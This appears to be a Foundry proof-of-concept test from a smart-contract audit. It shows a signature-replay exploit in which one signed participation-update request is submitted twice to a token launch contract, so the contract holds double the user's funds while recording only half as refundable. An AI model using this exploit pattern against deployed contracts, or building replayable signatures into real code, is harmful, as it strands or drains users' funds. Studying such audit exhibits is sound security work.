// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "forge-std/Test.sol";

contract Exploit_212_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _createInitialParticipation();
        _replayUpdate();
    }

    function _createInitialParticipation() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), 2000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _replayUpdate() private {
        bytes32 newId = keccak256("replayed-new-participation");

        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        launch.updateParticipation(req, sig);
        launch.updateParticipation(req, sig);
        vm.stopPrank();

        uint256 recorded = launch.getParticipationInfo(newId).currencyAmount;
        uint256 held = currency.balanceOf(address(launch));

        assertEq(recorded, 1000 * 10 ** launch.tokenDecimals(), "recorded refundable");
        assertEq(held, 2000 * 10 ** launch.tokenDecimals(), "contract holds double");
        assertGt(held, recorded, "stranded funds");
        assertEq(currency.balanceOf(user1), 0, "user drained");
    }
}
